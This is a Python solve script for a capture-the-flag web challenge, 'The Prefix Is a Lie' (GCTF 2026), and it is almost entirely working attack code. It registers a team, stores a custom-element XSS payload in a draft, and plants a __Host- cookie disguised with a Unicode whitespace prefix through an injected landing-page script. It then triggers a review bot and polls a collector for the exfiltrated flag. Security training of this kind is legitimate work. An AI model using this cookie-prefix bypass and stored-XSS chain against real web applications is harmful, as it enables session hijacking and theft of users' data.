"""
Automated End-to-End Exploit for 'The Prefix Is a Lie' (GCTF 2026).
Demonstrates the full vulnerability chain:
1. Custom element tag name encoding via macro vocabulary.
2. Tenant landing page cookie planting with Unicode prefix whitespace.
3. Path-precedence cookie collision and server-side first-wins resolution.
4. Wasm macro decoding to stored DOM XSS in review console.
5. Review capability redemption and collector exfiltration.
6. Offline cryptographic commitment verification.
"""

import sys
import os
import time
import requests
import json
import subprocess
from typing import Optional

# Canonical exploit tag derived from public widget.wasm reverse engineering
CANONICAL_EXPLOIT_TAG = "x-m0m1m2m3m4m5m6m7m8m9"

def run_exploit(base_url: str = "https://web-chal1.gryphons.sg", requested_name: str = "team-alpha", token: Optional[str] = None):
    team_id = requested_name  
    base_url = base_url.rstrip("/")
    print(f"[*] Starting participant exploit against {base_url} (Team: {team_id})...")

    # 1. Obtain team access token via public registration API if not supplied
    team_token = token
    if not team_token:
        print(f"[*] Initializing credentials via public onboarding: POST /tenant/{team_id}/api/register...")
        reg_resp = requests.post(f"{base_url}/tenant/{team_id}/api/register", json={}, timeout=5)
        if reg_resp.status_code == 200:
            body = reg_resp.json()
            team_token = body.get("team_token")
            team_id = body.get("team_id", team_id)  
            print(f"[+] Obtained team_id={team_id} token={team_token}")
        else:
            print(f"[-] Failed to register team: {reg_resp.text}")
            return False

    auth_headers = {"X-Team-Token": team_token, "Content-Type": "application/json"}

    # 2. Exploit tag from widget.wasm
    custom_tag = CANONICAL_EXPLOIT_TAG
    print(f"[+] Custom element exploit tag: <{custom_tag}> (Length: {len(custom_tag)} chars)")

    # 3. Create attacker draft
    draft_id = f"exploit-pwn-draft-{int(time.time())}"
    draft_payload = f"<{custom_tag}></{custom_tag}>"
    draft_resp = requests.post(
        f"{base_url}/tenant/{team_id}/api/drafts",
        headers=auth_headers,
        json={"draft_id": draft_id, "title": "Quarterly Financial Audit", "content": draft_payload},
        timeout=5
    )
    if draft_resp.status_code != 200:
        print(f"[-] Failed to create draft: {draft_resp.text}")
        return False
    print(f"[+] Attacker draft '{draft_id}' created successfully.")

    # 4. Configure tenant landing page to plant Unicode-prefixed cookie
    en_quad = "\u2000"   
    landing_script = (
        f'document.cookie = "{en_quad}__Host-activeDraft={draft_id}; '
        f'path=/review; SameSite=None; Secure";\n'
        f'window.cookieSet = true;\n'
    )
    landing_resp = requests.post(
        f"{base_url}/tenant/{team_id}/api/landing",
        headers=auth_headers,
        json={"landing_script": landing_script, "landing_title": "Investor Relations"},
        timeout=5
    )
    if landing_resp.status_code != 200:
        print(f"[-] Failed to update landing page: {landing_resp.text}")
        return False
    print(f"[+] Tenant landing page configured with cookie-planting payload.")

    # 5. Launch review bot
    job_resp = requests.post(
        f"{base_url}/tenant/{team_id}/api/review-job",
        headers=auth_headers,
        json={"draft_id": draft_id},
        timeout=5
    )
    if job_resp.status_code != 200:
        print(f"[-] Failed to request review job: {job_resp.text}")
        return False
    job_data = job_resp.json()
    job_id = job_data["job_id"]
    print(f"[+] Review job submitted. Job ID: {job_id}")

    # 6. Poll collector for exfiltrated flag
    print("[*] Polling collector for reviewer bot deposit...")

    before = 0
    try:
        pre = requests.get(
            f"{base_url}/collector/{team_id}/submissions",
            headers={"X-Team-Token": team_token},
            timeout=5,
        )
        if pre.status_code == 200:
            before = len(pre.json().get("submissions", []))
    except requests.RequestException:
        pass

    collected_flag = None
    for attempt in range(25):
        time.sleep(1.0)
        try:
            col_resp = requests.get(
                f"{base_url}/collector/{team_id}/submissions",
                headers={"X-Team-Token": team_token},
                timeout=5,
            )
        except requests.RequestException:
            continue
        if col_resp.status_code != 200:
            continue
        subs = col_resp.json().get("submissions", [])
        for s in subs[before:]:
            if isinstance(s, dict) and s.get("status") == "AUTHENTIC":
                collected_flag = s["flag"]
                break
        if collected_flag:
            print(f"[+] Received authentic deposit at attempt {attempt + 1}: {collected_flag}")
            break

    # 7. Verify flag authenticity using participant verify_flag.py script
    verify_script = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "dist", "verify_flag.py"))
    if os.path.exists(verify_script):
        res = subprocess.run([sys.executable, verify_script, collected_flag], capture_output=True, text=True)
        if res.returncode == 0 and "FLAG VALID" in res.stdout:
            print(f"[+] SUCCESS! Verified Genuine Flag: {collected_flag}")
            return True
        else:
            print(f"[-] Warning: Received flag verification failed: {res.stdout.strip()}")
            return False
    else:
        if collected_flag.startswith("GCTF26{") and collected_flag.endswith("}"):
            print(f"[+] SUCCESS! Received Flag: {collected_flag}")
            return True
        return False

if __name__ == "__main__":
    target = sys.argv[1] if len(sys.argv) > 1 else "https://web-chal1.gryphons.sg"
    team   = sys.argv[2] if len(sys.argv) > 2 else "team-alpha"
    ok = run_exploit(target, team)   # token arg dropped
    sys.exit(0 if ok else 1)